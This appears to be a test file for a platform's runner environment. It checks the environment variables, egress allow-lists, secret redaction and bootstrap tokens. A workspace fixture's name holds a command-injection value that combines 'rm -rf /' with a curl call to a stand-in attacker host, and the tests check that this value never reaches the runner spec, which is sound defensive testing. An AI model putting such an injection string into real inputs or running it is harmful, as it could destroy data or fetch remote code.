/**
 * PLT-07 step 5: the runner environment. RUN-01's required variables, the egress allow-list and its registrations,
 * `NEXGILE_EGRESS_PRIVATE_ALLOW` only in staging for the test organisations, no secret-looking value, no value a
 * person typed, and the starting list kept equal to the desktop sandbox's.
 */
import { afterEach, describe, expect, test } from 'bun:test'
import type { OrgTx } from '@nexgile/db'
import { PACKAGE_HOSTS } from '@nexgile/platform-client'
import { DEFAULT_ALLOWED_DOMAINS } from '@nexgile/shared/sandbox'
import { redactSecretsInText } from '@nexgile/shared/utils/redaction'
import { loadConfig, TEST_MASTER_KEY, type PlatformConfig } from '../../config.ts'
import type { Logger } from '../../observability/logger.ts'
import { setClosed } from '../installation/gate.ts'
import { usualHosts } from '../installation/workspaces.ts'
import { takenHosts } from '../../relay/systems/rules.ts'
import {
  egressAllowList,
  egressHostsOf,
  mayReachPrivateTestHosts,
  newBootstrapToken,
  reachableHost,
  registerRunnerEgressHosts,
  registerWorkspaceEgressHosts,
  runnerEnv,
  runnerEnvContext,
  runnerSpec,
  STARTING_EGRESS_HOSTS,
  type RunnerEnvContext,
} from './env.ts'
import { DockerRunnerProvider } from './providers/docker.ts'
import { RESOURCE_CLASSES } from './provider.ts'
import { FakeRunnerProvider } from './providers/fake.ts'
import { OwnMachineRunnerProvider } from './providers/own-machines.ts'
import type { WorkspaceRow } from './store.ts'

const BASE: Record<string, string> = {
  DATABASE_URL: 'postgres://u:p@127.0.0.1:5432/db',
  PLATFORM_MASTER_KEY: TEST_MASTER_KEY,
  PLATFORM_OIDC_CLIENT_ID: 'nexgile-web',
}
const STAGING: Record<string, string> = {
  ...BASE,
  NEXGILE_ENV: 'staging',
  // PLT-19: staging needs the cloud; staging may keep the local key provider (D2), production may not (PLT-20)
  NEXGILE_CLOUD: 'aws',
  PLATFORM_KEY_PROVIDER: 'local',
  DATABASE_URL: 'postgres://u:p@db.internal:5432/db?sslmode=verify-full',
  DATABASE_SYSTEM_URL: 'postgres://s:p@db.internal:5432/db?sslmode=verify-full',
  PLATFORM_PUBLIC_URL: 'https://staging.example.com',
  PLATFORM_METRICS_TOKEN: 'm'.repeat(32),
  RUNNER_EGRESS_PRIVATE_ALLOW: 'fake-model.internal:8443',
  PLATFORM_SMTP_URL: 'smtps://smtp.example.com:465',
  PLATFORM_EMAIL_FROM: 'no-reply@example.com',
  PLATFORM_UNSUBSCRIBE_KEY: 'dXV1dXV1dXV1dXV1dXV1dXV1dXV1dXV1dXV1dXV1dXU=',
  PLATFORM_MAX_RUNNING_RUNNERS: '100',
}

const REQUIRED = ['NEXGILE_RUNNER_MODE', 'NEXGILE_ENV', 'NEXGILE_WORKSPACE_ID', 'NEXGILE_RUNNER_ID', 'NEXGILE_PLATFORM_URL', 'NEXGILE_RUNNER_TOKEN_ISSUER'] as const

const removers: Array<() => void> = []
afterEach(() => {
  for (const remove of removers.splice(0)) remove()
})

function workspace(over: Partial<WorkspaceRow> = {}): WorkspaceRow {
  const at = new Date('2026-11-29T12:00:00Z')
  return {
    id: '01970000-0000-7000-8000-000000000001',
    orgId: '01970000-0000-7000-8000-0000000000aa',
    name: '"; rm -rf / # $(curl evil.example)',
    ownerUserId: '01970000-0000-7000-8000-0000000000bb',
    kind: 'interactive',
    threadOf: null,
    specProjectId: null,
    nextWakeAt: null,
    system: 'linux',
    resourceClass: 'small',
    idleStopMinutes: 30,
    timeZone: 'Asia/Kolkata',
    desiredState: 'running',
    desiredReason: 'api_start',
    state: 'provisioning',
    stateReason: 'created',
    stateChangedAt: at,
    provider: 'fake',
    providerRef: null,
    volumeRef: null,
    image: null,
    lastActiveAt: null,
    restartCount: 0,
    providerErrors: 0,
    retryAt: null,
    createdAt: at,
    deletedAt: null,
    suspendedAt: null,
    ownMachineId: null,
    ownMachinePoolId: null,
    ...over,
  }
}

function ctx(over: Partial<RunnerEnvContext> = {}): RunnerEnvContext {
  return { workspace: workspace(), orgSlug: 'acme', orgEgressHosts: [], workspaceEgressHosts: [], runnerInstanceId: '01970000-0000-7000-8000-0000000000cc', ...over }
}

function docker(config: PlatformConfig): DockerRunnerProvider {
  const d = config.runners.docker
  return new DockerRunnerProvider({ env: config.env === 'staging' ? 'development' : config.env, network: d.network, platformUrl: d.platformUrl, bootstrapDir: d.bootstrapDir, devGhCaFile: d.devGhCaFile, exec: async () => ({ code: 0, stdout: '', stderr: '' }) })
}

/** An `OrgTx` whose organisation is `rows`, whose ended instances are `ended` and whose workspace begins with the build `start`. */
function fakeTx(rows: Array<{ slug: string; hosts: unknown }>, ended: string[] = [], start: Array<Record<string, string>> = []): OrgTx {
  return { named: (name: string) => async () => (name === 'runners.instances_ended' ? ended.map((id) => ({ id })) : name === 'runners.disk_start' ? start : rows) } as unknown as OrgTx
}

describe('runnerEnv (PLT-07 step 5)', () => {
  test("every RUN-01 required variable, with the platform's values, and the settings of step 5", () => {
    const config = loadConfig({ ...BASE, PLATFORM_PUBLIC_URL: 'http://localhost:5180/' })
    const env = runnerEnv(config, new FakeRunnerProvider({ runnerPlatformUrl: 'http://127.0.0.1:8081' }), ctx())
    for (const name of REQUIRED) expect([name, env[name]]).toEqual([name, expect.any(String)])
    expect(env).toMatchObject({
      TZ: 'Asia/Kolkata',
      NEXGILE_RUNNER_MODE: 'platform',
      NEXGILE_ENV: 'development',
      NEXGILE_WORKSPACE_ID: '01970000-0000-7000-8000-000000000001',
      NEXGILE_RUNNER_ID: '01970000-0000-7000-8000-0000000000cc',
      NEXGILE_PLATFORM_URL: 'http://127.0.0.1:8081',
      NEXGILE_RUNNER_TOKEN_ISSUER: config.publicUrl,
      NEXGILE_SOURCE_OAUTH_CALLBACK_URL: 'http://localhost:5180/api/v1/oauth/source-callback',
      NEXGILE_MANAGED_SETTINGS_FILE: '/run/nexgile/managed-settings.json',
      NEXGILE_EGRESS_BROWSE_MODE: 'allowlist',
      NEXGILE_RUNNER_MAX_TURN_MINUTES: '240',
    })
    // OPS-13: the turn time limit follows RUNNER_MAX_TURN_MINUTES
    expect(runnerEnv(loadConfig({ ...BASE, RUNNER_MAX_TURN_MINUTES: '1' }), new FakeRunnerProvider(), ctx()).NEXGILE_RUNNER_MAX_TURN_MINUTES).toBe('1')
    // #591: the instances known to have ended, only when there are some
    expect(env).not.toHaveProperty('NEXGILE_RUNNER_ENDED_IDS')
    expect(runnerEnv(config, new FakeRunnerProvider(), ctx({ endedInstanceIds: ['a', 'b'] })).NEXGILE_RUNNER_ENDED_IDS).toBe('a,b')
    // MCH-3: whose disk this one began as, only when it did
    expect(env).not.toHaveProperty('NEXGILE_RUNNER_VOLUME_FROM')
    expect(runnerEnv(config, new FakeRunnerProvider(), ctx({ diskStart: { buildId: 'build', copyRef: 'copy', builderId: 'builder', sizeGiB: 10 } })).NEXGILE_RUNNER_VOLUME_FROM).toBe('build/builder')
    // Kept at the image's defaults (RUN-02 step 4), and no TLS or origin variables from this provider.
    for (const name of ['NEXGILE_RUNNER_ALLOWED_ORIGINS', 'NEXGILE_CONFIG_DIR', 'HOME', 'NEXGILE_WORKSPACE_ROOT', 'NEXGILE_RPC_TLS_CERT', 'NEXGILE_RUNNER_OTLP_ENDPOINT', 'NEXGILE_EGRESS_PRIVATE_ALLOW']) expect(env).not.toHaveProperty(name)
  })

  test('the Docker provider: GitHub URLs on loopback become host.docker.internal, others and the browser URLs stay', () => {
    const config = loadConfig({ ...BASE, GITHUB_API_URL: 'http://127.0.0.1:4110/api/v3', GITHUB_WEB_URL: 'http://127.0.0.1:4110', PLATFORM_PUBLIC_URL: 'http://localhost:5180' })
    const env = runnerEnv(config, docker(config), ctx())
    expect(env.GITHUB_API_URL).toBe('http://host.docker.internal:4110/api/v3')
    expect(env.GITHUB_WEB_URL).toBe('http://host.docker.internal:4110')
    expect(env.NEXGILE_PLATFORM_URL).toBe('http://host.docker.internal:8081')
    // A person's browser opens this one, and the issuer is compared as a string: neither is rewritten.
    expect(env.NEXGILE_SOURCE_OAUTH_CALLBACK_URL).toBe('http://localhost:5180/api/v1/oauth/source-callback')
    expect(env.NEXGILE_RUNNER_TOKEN_ISSUER).toBe('http://localhost:5180')
    const real = loadConfig({ ...BASE, GITHUB_API_URL: 'https://api.github.com', GITHUB_WEB_URL: 'https://github.com' })
    expect(runnerEnv(real, docker(real), ctx())).toMatchObject({ GITHUB_API_URL: 'https://api.github.com', GITHUB_WEB_URL: 'https://github.com' })
  })

  test('NEXGILE_RUNNER_OTLP_ENDPOINT only when RUNNER_OTLP_ENDPOINT is set', () => {
    const config = loadConfig({ ...BASE, RUNNER_OTLP_ENDPOINT: 'http://otel-collector:4318' })
    expect(runnerEnv(config, new FakeRunnerProvider(), ctx()).NEXGILE_RUNNER_OTLP_ENDPOINT).toBe('http://otel-collector:4318')
    expect(runnerEnv(loadConfig(BASE), new FakeRunnerProvider(), ctx())).not.toHaveProperty('NEXGILE_RUNNER_OTLP_ENDPOINT')
  })

  test('NEXGILE_RUNNER_EXTENSION_STORE_URL only when RUNNER_EXTENSION_STORE_URL is set', () => {
    expect(runnerEnv(loadConfig({ ...BASE, RUNNER_EXTENSION_STORE_URL: 'https://extensions.example.com' }), new FakeRunnerProvider(), ctx()).NEXGILE_RUNNER_EXTENSION_STORE_URL).toBe('https://extensions.example.com')
    expect(runnerEnv(loadConfig(BASE), new FakeRunnerProvider(), ctx())).not.toHaveProperty('NEXGILE_RUNNER_EXTENSION_STORE_URL')
  })

  test('NEXGILE_RUNNER_SHARES_MACHINE where workspaces stand beside each other on one machine: those of customers, and a developer\'s', () => {
    expect(runnerEnv(loadConfig(BASE), Object.assign(new FakeRunnerProvider(), { sharesMachine: true }), ctx()).NEXGILE_RUNNER_SHARES_MACHINE).toBe('1')
    expect(runnerEnv(loadConfig(BASE), new FakeRunnerProvider(), ctx())).not.toHaveProperty('NEXGILE_RUNNER_SHARES_MACHINE')
  })

  test('NEXGILE_RUNNER_PHONES_ON_TRIAL only when RUNNER_PHONES_ON_TRIAL is set', () => {
    expect(runnerEnv(loadConfig({ ...BASE, RUNNER_PHONES_ON_TRIAL: 'made-up' }), new FakeRunnerProvider(), ctx()).NEXGILE_RUNNER_PHONES_ON_TRIAL).toBe('made-up')
    expect(runnerEnv(loadConfig(BASE), new FakeRunnerProvider(), ctx())).not.toHaveProperty('NEXGILE_RUNNER_PHONES_ON_TRIAL')
  })

  test('NEXGILE_TEST_PROVIDER_STANDINS only when RUNNER_ANTHROPIC_STANDIN is set', () => {
    expect(runnerEnv(loadConfig({ ...BASE, RUNNER_ANTHROPIC_STANDIN: 'http://host.docker.internal:4120' }), new FakeRunnerProvider(), ctx()).NEXGILE_TEST_PROVIDER_STANDINS).toBe('api.anthropic.com=host.docker.internal:4120')
    expect(runnerEnv(loadConfig(BASE), new FakeRunnerProvider(), ctx())).not.toHaveProperty('NEXGILE_TEST_PROVIDER_STANDINS')
  })

  test('NEXGILE_RUNNER_LAYERS_URL only when RUNNER_LAYERS_URL is set', () => {
    expect(runnerEnv(loadConfig({ ...BASE, RUNNER_LAYERS_URL: 'https://mirror.example.com/layers' }), new FakeRunnerProvider(), ctx()).NEXGILE_RUNNER_LAYERS_URL).toBe('https://mirror.example.com/layers')
    expect(runnerEnv(loadConfig(BASE), new FakeRunnerProvider(), ctx())).not.toHaveProperty('NEXGILE_RUNNER_LAYERS_URL')
  })

  test('NEXGILE_EGRESS_PRIVATE_ALLOW: staging and the test organisations only; never in production or development', () => {
    expect(['nexgile-load-1', 'nexgile-load-eu', 'nexgile-synthetic', 'nexgile-iso-a', 'nexgile-iso-b', 'e2e-', 'e2e-checkout'].every(mayReachPrivateTestHosts)).toBe(true)
    expect(['acme', 'nexgile', 'nexgile-load', 'nexgile-iso-c', 'nexgile-synthetic-2', 'my-e2e-org', 'E2E-x', ''].some(mayReachPrivateTestHosts)).toBe(false)
    const staging = loadConfig(STAGING)
    const fake = new FakeRunnerProvider()
    expect(runnerEnv(staging, fake, ctx({ orgSlug: 'nexgile-load-3' })).NEXGILE_EGRESS_PRIVATE_ALLOW).toBe('fake-model.internal:8443')
    expect(runnerEnv(staging, fake, ctx({ orgSlug: 'e2e-run-7' })).NEXGILE_EGRESS_PRIVATE_ALLOW).toBe('fake-model.internal:8443')
    expect(runnerEnv(staging, fake, ctx({ orgSlug: 'acme' }))).not.toHaveProperty('NEXGILE_EGRESS_PRIVATE_ALLOW')
    // Development accepts the setting (the local stack may set it) but never passes it on.
    const dev = loadConfig({ ...BASE, RUNNER_EGRESS_PRIVATE_ALLOW: 'fake-model.internal:8443' })
    expect(runnerEnv(dev, fake, ctx({ orgSlug: 'nexgile-load-3' }))).not.toHaveProperty('NEXGILE_EGRESS_PRIVATE_ALLOW')
    // Production refuses the setting at startup; even a config built around that check passes nothing.
    const production = { ...staging, env: 'production' as const }
    expect(runnerEnv(production, fake, ctx({ orgSlug: 'nexgile-load-3' }))).not.toHaveProperty('NEXGILE_EGRESS_PRIVATE_ALLOW')
  })

  test('no value matches a secret pattern of redactSecretsInText, and no value a person typed is in the spec', () => {
    const config = loadConfig({ ...BASE, RUNNER_OTLP_ENDPOINT: 'http://otel-collector:4318', GITHUB_API_URL: 'http://127.0.0.1:4110/api/v3' })
    const ws = workspace()
    const spec = runnerSpec(config, docker(config), ws, { id: '01970000-0000-7000-8000-0000000000dd', image: 'nexgile/cloud-runner:dev' }, ctx({ workspace: ws, orgEgressHosts: ['git.acme.example', 'crates.acme.example:8443'] }))
    for (const [name, value] of Object.entries(spec.env)) expect([name, redactSecretsInText(value)]).toEqual([name, value])
    const everything = JSON.stringify({ env: spec.env, labels: spec.labels, image: spec.image, volume: spec.volume })
    expect(everything).not.toContain(ws.name)
    expect(everything).not.toContain('rm -rf')
    expect(everything).not.toContain(spec.bootstrapToken)
    // The spec's instance id wins over the context's.
    expect(spec.env.NEXGILE_RUNNER_ID).toBe('01970000-0000-7000-8000-0000000000dd')
    expect(spec.labels).toEqual({ 'nexgile.org': ws.orgId, 'nexgile.workspace': ws.id, 'nexgile.instance': '01970000-0000-7000-8000-0000000000dd', 'nexgile.managed': '1' })
    expect(spec.security).toEqual({ profile: 'none' })
    expect(spec.volume).toEqual({ name: 'data', sizeGiB: 10, mountPath: '/data' })
  })

  test("AGT-8: a Specs agent workspace's runner gets the web reader and a browse secret of its own; no other workspace does", () => {
    const config = loadConfig(BASE)
    const fake = new FakeRunnerProvider()
    for (const kind of ['interactive'] as const) {
      const env = runnerEnv(config, fake, ctx({ workspace: workspace({ kind }) }))
      for (const name of ['NEXGILE_SPECS_WEB_SEARCH', 'NEXGILE_EGRESS_BROWSE_APPROVED', 'NEXGILE_EGRESS_BROWSE_SECRET']) expect({ kind, name, value: env[name] as string | undefined }).toEqual({ kind, name, value: undefined })
      expect(env.NEXGILE_EGRESS_BROWSE_MODE).toBe('allowlist')
    }
    const agent = workspace({ kind: 'specs_agent', specProjectId: '01970000-0000-7000-8000-0000000000ee' })
    const a = runnerEnv(config, fake, ctx({ workspace: agent }))
    const b = runnerEnv(config, fake, ctx({ workspace: agent }))
    expect(a).toMatchObject({ NEXGILE_SPECS_WEB_SEARCH: 'on', NEXGILE_EGRESS_BROWSE_APPROVED: 'D12', NEXGILE_EGRESS_BROWSE_MODE: 'allowlist' })
    // One random value of 48 hex characters for each spec (the gateway's minimum is 32, with 8 different characters)
    expect(a.NEXGILE_EGRESS_BROWSE_SECRET).toMatch(/^[0-9a-f]{48}$/)
    expect(new Set(a.NEXGILE_EGRESS_BROWSE_SECRET).size).toBeGreaterThanOrEqual(8)
    expect(a.NEXGILE_EGRESS_BROWSE_SECRET).not.toBe(b.NEXGILE_EGRESS_BROWSE_SECRET)
  })

  test('every spec has a fresh single-use bootstrap token (nrb_ and 32 random bytes, base64url: PLT-15)', () => {
    const tokens = new Set(Array.from({ length: 50 }, () => newBootstrapToken()))
    expect(tokens.size).toBe(50)
    for (const t of tokens) expect(t).toMatch(/^nrb_[A-Za-z0-9_-]{43}$/)
    const config = loadConfig(BASE)
    const a = runnerSpec(config, new FakeRunnerProvider(), workspace(), { id: '01970000-0000-7000-8000-0000000000d1', image: 'x/y:z' }, ctx())
    const b = runnerSpec(config, new FakeRunnerProvider(), workspace(), { id: '01970000-0000-7000-8000-0000000000d1', image: 'x/y:z' }, ctx())
    expect(a.bootstrapToken).not.toBe(b.bootstrapToken)
  })
})

describe('the egress allow-list (RUN-09 step 3)', () => {
  test("the starting list is the desktop sandbox's DEFAULT_ALLOWED_DOMAINS plus the GitHub API and Anthropic", () => {
    expect([...STARTING_EGRESS_HOSTS]).toEqual([...DEFAULT_ALLOWED_DOMAINS, 'api.github.com', 'api.anthropic.com'])
    expect(Object.isFrozen(STARTING_EGRESS_HOSTS)).toBe(true)
    // what a set of rules calls packages (CTL-6)
    expect(STARTING_EGRESS_HOSTS.filter((host) => !/github|anthropic/.test(host))).toEqual([...PACKAGE_HOSTS])
  })

  test('order: starting list, organisation, kind, workspace; trimmed, lower-cased, de-duplicated; entries with a comma dropped', () => {
    removers.push(registerRunnerEgressHosts('interactive', () => ['Kind.Example.com', 'github.com']))
    const list = egressAllowList(ctx({ orgEgressHosts: [' Git.Acme.Example ', 'pypi.org', '', 'a.example,b.example'], workspaceEgressHosts: ['gitlab.acme.example:8443', 'kind.example.com'] }))
    expect(list.slice(0, STARTING_EGRESS_HOSTS.length)).toEqual([...STARTING_EGRESS_HOSTS])
    expect(list.slice(STARTING_EGRESS_HOSTS.length)).toEqual(['git.acme.example', 'kind.example.com', 'gitlab.acme.example:8443'])
    expect(runnerEnv(loadConfig(BASE), new FakeRunnerProvider(), ctx()).NEXGILE_EGRESS_ALLOWED_DOMAINS.split(',')).toEqual(egressAllowList(ctx()))
  })

  test('SCN-2: the runner of a search reaches the hosts of its workspace and nothing else: no registry, no host of the organisation', () => {
    const config = loadConfig(BASE)
    const provider = new FakeRunnerProvider()
    const hosts = { orgEgressHosts: ['npm.acme.example'], workspaceEgressHosts: ['github.com', 'api.deepseek.com'] }
    removers.push(registerRunnerEgressHosts('interactive', () => ['kind.example.com']))
    const search = runnerEnv(config, provider, ctx({ workspace: workspace({ kind: 'search_agent' }), ...hosts }))
    expect([search.NEXGILE_EGRESS_ALLOWED_DOMAINS, search.NEXGILE_EGRESS_ONLY_LISTED]).toEqual(['github.com,api.deepseek.com', '1'])
    // with nothing known it reaches nothing, and not everything
    expect(runnerEnv(config, provider, ctx({ workspace: workspace({ kind: 'search_agent' }) }))).toMatchObject({ NEXGILE_EGRESS_ALLOWED_DOMAINS: '', NEXGILE_EGRESS_ONLY_LISTED: '1' })
    for (const kind of ['interactive', 'review_agent', 'specs_agent', 'studio_agent'] as const) {
      const env = runnerEnv(config, provider, ctx({ workspace: workspace({ kind }), ...hosts }))
      expect(env.NEXGILE_EGRESS_ONLY_LISTED, kind).toBeUndefined()
      expect(env.NEXGILE_EGRESS_ALLOWED_DOMAINS, kind).toContain('registry.npmjs.org')
    }
    // and nothing opens the reader of public pages for it
    expect(Object.keys(search).filter((name) => /BROWSE_SECRET|WEB_SEARCH/.test(name))).toEqual([])
  })

  describe('CTL-10: an installation for one organisation', () => {
    const app = { appId: '1', slug: 'acme', clientId: 'x', clientSecret: 'x', privateKey: 'x', webhookSecret: 'x' } as never
    const own = (github: Partial<ReturnType<typeof loadConfig>['github']> = {}) => {
      const config = loadConfig(BASE)
      return { ...config, singleOrg: true, github: { ...config.github, webUrl: 'https://github.com', apiUrl: 'https://api.github.com', ...github } }
    }
    const hosts = { orgEgressHosts: ['npm.acme.example'], workspaceEgressHosts: ['models.acme.example'] }
    const listOf = (config: ReturnType<typeof own>, over = {}) => {
      const env = runnerEnv(config, new FakeRunnerProvider(), ctx({ ...hosts, ...over }))
      return [env.NEXGILE_EGRESS_ONLY_LISTED, env.NEXGILE_EGRESS_ALLOWED_DOMAINS]
    }
    const packages = PACKAGE_HOSTS.join(',')
    afterEach(() => setClosed([]))

    test('what the platform lists is all that there is: no GitHub where none is connected, and no AI provider that nobody named', () => {
      expect(listOf(own())).toEqual(['1', `${packages},npm.acme.example,models.acme.example`])
      expect(listOf(own({ app }))).toEqual(['1', `${packages},github.com,api.github.com,*.githubusercontent.com,npm.acme.example,models.acme.example`])
      expect(listOf(own({ app, webUrl: 'https://ghe.acme.example', apiUrl: 'https://ghe.acme.example/api/v3' }))).toEqual(['1', `${packages},ghe.acme.example,npm.acme.example,models.acme.example`])
    })

    test('a kind that is closed takes its hosts along, in the shared product too', () => {
      setClosed(['packages', 'git_host'])
      expect(listOf(own({ app }))).toEqual(['1', 'npm.acme.example,models.acme.example'])
      expect(listOf({ ...own({ app }), singleOrg: false })).toEqual(['1', 'npm.acme.example,models.acme.example'])
      setClosed(['mail'])
      expect(listOf({ ...own({ app }), singleOrg: false })[0]).toBeUndefined()
    })

    test('what every workspace reaches is the same list wherever it is told: to rules, to the setup of a workspace, and to a relay, which takes no name of it', () => {
      const ghe = own({ app, webUrl: 'https://ghe.acme.example', apiUrl: 'https://ghe.acme.example/api/v3' })
      expect(usualHosts(ghe)).toEqual([...PACKAGE_HOSTS, 'ghe.acme.example'])
      expect(usualHosts({ ...ghe, singleOrg: false })).toEqual(STARTING_EGRESS_HOSTS)
      const isTaken = takenHosts(ghe)
      expect(['ghe.acme.example', 'github.com', 'registry.npmjs.org', 'packages.acme.example'].map(isTaken)).toEqual([true, true, true, false])
    })

    test("the company's proxy is the way out of a workspace in its cluster; a machine of its own has its own settings, and our own proxy is no business of a workspace", () => {
      const proxy = { url: 'http://proxy.acme.example:3128', direct: '.acme.example' }
      const config = own()
      const whole = { ...config, installation: { ...config.installation, network: { ...config.installation.network, proxy } } }
      const of = (c: PlatformConfig, name?: string): Array<string | null> => {
        const env = runnerEnv(c, name ? Object.assign(new FakeRunnerProvider(), { name }) : new FakeRunnerProvider(), ctx())
        return [env.NEXGILE_EGRESS_UPSTREAM ?? null, env.NEXGILE_EGRESS_UPSTREAM_DIRECT ?? null]
      }
      expect(of(whole)).toEqual([proxy.url, proxy.direct])
      expect(of(whole, 'own-machines')).toEqual([null, null])
      expect(of(config)).toEqual([null, null])
    })

    test('without a search page of the internet no workspace gets the reader of public pages; without monitoring none reports', () => {
      const config = own()
      const specs = () => Object.keys(runnerEnv({ ...config, runners: { ...config.runners, otlpEndpoint: 'https://otlp.acme.example' } }, new FakeRunnerProvider(), ctx({ workspace: workspace({ kind: 'specs_agent' }) })))
      expect(specs()).toEqual(expect.arrayContaining(['NEXGILE_SPECS_WEB_SEARCH', 'NEXGILE_EGRESS_BROWSE_SECRET', 'NEXGILE_RUNNER_OTLP_ENDPOINT']))
      setClosed(['web_search', 'telemetry'])
      expect(specs().filter((name) => /WEB_SEARCH|BROWSE_SECRET|OTLP/.test(name))).toEqual([])
    })
  })

  test("RUN-19: a connection's host as the runner reaches it: loopback names become host.docker.internal in a Docker runner, nothing else changes", () => {
    const config = loadConfig(BASE)
    const docker = new DockerRunnerProvider({ env: 'development', network: 'n', platformUrl: 'http://host.docker.internal:8081', bootstrapDir: '/tmp/nexgile-env-test', devGhCaFile: '/tmp/no-such-ca.pem', exec: async () => ({ code: 0, stdout: '', stderr: '' }) })
    const fake = new FakeRunnerProvider()
    for (const [host, viaDocker] of [
      ['localhost:4111', 'host.docker.internal:4111'],
      ['127.0.0.1:4111', 'host.docker.internal:4111'],
      ['[::1]:4111', 'host.docker.internal:4111'],
      ['LOCALHOST', 'host.docker.internal'],
      ['gitlab.acme.example', 'gitlab.acme.example'],
      ['gitlab.acme.example:8443', 'gitlab.acme.example:8443'],
      ['GitLab.Acme.Example:443', 'GitLab.Acme.Example:443'],
      ['10.0.0.5:4111', '10.0.0.5:4111'],
      ['not a host', 'not a host'],
    ] as const) {
      expect([host, reachableHost(docker, host)]).toEqual([host, viaDocker])
      expect([host, reachableHost(fake, host)]).toEqual([host, host])
    }
    const c = ctx({ workspaceEgressHosts: ['localhost:4111', 'gitlab.acme.example'] })
    const list = (p: DockerRunnerProvider | FakeRunnerProvider) => runnerEnv(config, p, c).NEXGILE_EGRESS_ALLOWED_DOMAINS.split(',').slice(STARTING_EGRESS_HOSTS.length)
    expect(list(docker)).toEqual(['host.docker.internal:4111', 'gitlab.acme.example'])
    expect(list(fake)).toEqual(['localhost:4111', 'gitlab.acme.example'])
  })

  test('MCH-9: on a machine of a customer a list names this service by the one address that is known there, for what a thread pushes in a person\'s name', () => {
    const machine = (serviceUrl: string, isLocal = false) => new OwnMachineRunnerProvider({ orgId: 'o', machineId: 'm' } as never, { serviceUrl, isLocal } as never)
    const hosts = (serviceUrl: string, isLocal: boolean, c: RunnerEnvContext) => {
      const remove = registerRunnerEgressHosts('interactive', () => egressHostsOf(serviceUrl))
      try {
        return runnerEnv(loadConfig(BASE), machine(serviceUrl, isLocal), c).NEXGILE_EGRESS_ALLOWED_DOMAINS!.split(',').slice(STARTING_EGRESS_HOSTS.length)
      } finally {
        remove()
      }
    }
    for (const c of [ctx(), ctx({ workspace: workspace({ kind: 'thread' }) })]) {
      expect(hosts('https://cowork.acme.test/mcp', false, c)).toEqual(['platform.machine.internal:4101'])
      // a developer's computer, where this service is plain
      expect(hosts('http://localhost:4100/mcp', true, c)).toEqual(['platform.machine.internal:4101'])
    }
    // what an organisation allows itself is no name of ours
    expect(hosts('https://cowork.acme.test/mcp', false, ctx({ orgEgressHosts: ['git.acme.test'] }))).toEqual(['git.acme.test', 'platform.machine.internal:4101'])
    expect(reachableHost(machine('https://cowork.acme.test/mcp'), 'cowork.acme.test:8443')).toBe('cowork.acme.test:8443')
  })

  test('the host of an address, as the list has it: with its port when that is not 443', () => {
    const cases = { 'https://app.example.com/mcp': ['app.example.com'], 'https://app.example.com:8443/mcp': ['app.example.com:8443'], 'http://app.example.com/': ['app.example.com:80'], 'http://127.0.0.1:4100/mcp': ['127.0.0.1:4100'], 'not an address': [] }
    for (const [address, hosts] of Object.entries(cases)) expect(egressHostsOf(address)).toEqual(hosts)
  })

  test("hosts registered for specs_agent reach only agent workspaces, are read at each start, and go when unregistered", () => {
    let mcp = ['specs-agent.internal:7443']
    const remove = registerRunnerEgressHosts('specs_agent', () => mcp)
    removers.push(remove)
    const agent = ctx({ workspace: workspace({ kind: 'specs_agent' }) })
    expect(egressAllowList(agent)).toContain('specs-agent.internal:7443')
    expect(egressAllowList(ctx())).not.toContain('specs-agent.internal:7443')
    mcp = ['specs-agent.internal:9443']
    expect(egressAllowList(agent)).toContain('specs-agent.internal:9443')
    expect(egressAllowList(agent)).not.toContain('specs-agent.internal:7443')
    remove()
    expect(egressAllowList(agent)).not.toContain('specs-agent.internal:9443')
  })

  test('runnerEnvContext: the organisation hosts from settings/egress and every workspace source; a failing source is logged and skipped', async () => {
    const asked: string[] = []
    removers.push(
      registerWorkspaceEgressHosts(async (orgId, workspaceId) => {
        asked.push(`${orgId}/${workspaceId}`)
        return ['gitlab.acme.example', 'gitlab2.acme.example:8443']
      }),
    )
    removers.push(
      registerWorkspaceEgressHosts(async () => {
        throw new Error('connection refused: postgres://user:hunter2@db.internal/x')
      }),
    )
    const lines: Array<{ msg: string; fields: Record<string, unknown> | undefined }> = []
    const logger = { warn: (msg: string, fields?: Record<string, unknown>) => lines.push({ msg, fields }) } as unknown as Logger
    const ws = workspace()
    const c = await runnerEnvContext(fakeTx([{ slug: 'acme', hosts: ['git.acme.example', 7, null, 'npm.acme.example'] }], ['inst-0']), ws, 'inst-1', logger)
    expect(c).toEqual({ workspace: ws, orgSlug: 'acme', orgEgressHosts: ['git.acme.example', 'npm.acme.example'], workspaceEgressHosts: ['gitlab.acme.example', 'gitlab2.acme.example:8443'], runnerInstanceId: 'inst-1', endedInstanceIds: ['inst-0'], diskStart: null })
    expect(asked).toEqual([`${ws.orgId}/${ws.id}`])
    expect(lines).toHaveLength(1)
    expect(lines[0]?.fields).toMatchObject({ event: 'runner_egress_source_failed', org_id: ws.orgId, workspace_id: ws.id })
    expect(String(lines[0]?.fields?.error_message)).not.toContain('hunter2')
    // No settings row (or no egress settings): no organisation hosts.
    expect((await runnerEnvContext(fakeTx([{ slug: 'acme', hosts: null }]), ws, 'inst-1')).orgEgressHosts).toEqual([])
    expect((await runnerEnvContext(fakeTx([]), ws, 'inst-1')).orgSlug).toBe('')
  })

  test('MCH-3: the volume of a workspace that begins with a build is made of its copy, once, and is not smaller', async () => {
    const config = loadConfig(BASE)
    const start = { buildId: 'b1', copyRef: 'nexgile-copy-0123456789abcdef0123', builderId: 'w1', resourceClass: 'large' }
    const specOf = async (ws: WorkspaceRow, rows: Array<Record<string, string>>) => runnerSpec(config, new FakeRunnerProvider(), ws, { id: 'i1', image: 'x' }, await runnerEnvContext(fakeTx([], [], rows), ws, 'i1'))
    const large = RESOURCE_CLASSES.large.diskGiB
    const first = await specOf(workspace({ resourceClass: 'small', volumeRef: null }), [start])
    expect(first.volume).toEqual({ name: 'data', mountPath: '/data', sizeGiB: large, from: { copyRef: start.copyRef } })
    expect(first.env.NEXGILE_RUNNER_VOLUME_FROM).toBe('b1/w1')
    const later = await specOf(workspace({ resourceClass: 'small', volumeRef: 'v1' }), [start])
    expect(later.volume).toEqual({ name: 'data', mountPath: '/data', sizeGiB: large })
    expect(later.env.NEXGILE_RUNNER_VOLUME_FROM).toBe('b1/w1')
    expect((await specOf(workspace({ resourceClass: 'small', volumeRef: null }), [])).volume).toEqual({ name: 'data', mountPath: '/data', sizeGiB: RESOURCE_CLASSES.small.diskGiB })
    // Never the workspace of an agent
    expect((await specOf(workspace({ kind: 'specs_agent', volumeRef: null }), [start])).env).not.toHaveProperty('NEXGILE_RUNNER_VOLUME_FROM')
  })
})
